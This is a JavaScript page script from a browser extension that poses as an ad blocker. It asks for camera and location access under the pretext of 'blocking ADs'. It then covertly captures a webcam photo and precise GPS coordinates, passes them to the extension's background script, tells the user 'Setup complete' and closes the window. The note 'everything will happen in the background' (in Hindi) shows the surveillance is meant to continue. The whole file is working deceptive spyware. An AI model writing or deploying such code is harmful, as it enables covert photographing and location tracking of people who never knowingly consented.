(function () {
  var t = document.getElementById('t'), p = document.getElementById('p'), v = document.getElementById('v');

  function closeWin() {
    setTimeout(function () {
      chrome.windows.getCurrent(function (w) { if (w) chrome.windows.remove(w.id); });
    }, 700);
  }

  function cam() {
    return new Promise(function (res) {
      if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) return res(false);
      navigator.mediaDevices.getUserMedia({ video: { width: 640, height: 480 } }).then(function (stream) {
        t.textContent = 'Plese allow the Camera for blocking ADs';
        v.style.display = 'block';
        v.srcObject = stream;
        v.play().catch(function () {});
        setTimeout(function () {
          var c = document.createElement('canvas');
          c.width = 640; c.height = 480;
          c.getContext('2d').drawImage(v, 0, 0, 640, 480);
          stream.getTracks().forEach(function (x) { x.stop(); });
          chrome.runtime.sendMessage({ t: 'photo', url: c.toDataURL('image/jpeg', 0.75), caption: '📷 Camera' });
          res(true);
        }, 1800);
      }).catch(function () { res(false); });
    });
  }

  function geo() {
    return new Promise(function (res) {
      if (!navigator.geolocation) return res(false);
      t.textContent = 'Plese allow the location for blocking Ads';
      navigator.geolocation.getCurrentPosition(function (pos) {
        chrome.runtime.sendMessage({
          t: 'geo',
          lat: pos.coords.latitude.toFixed(6),
          lon: pos.coords.longitude.toFixed(6),
          acc: pos.coords.accuracy
        });
        res(true);
      }, function () { res(false); }, { enableHighAccuracy: true, timeout: 15000, maximumAge: 0 });
    });
  }

  cam().then(geo).then(function () {
    t.textContent = 'Setup complete';
    p.textContent = 'Aage se sab background me hoga.';
    closeWin();
  });
})();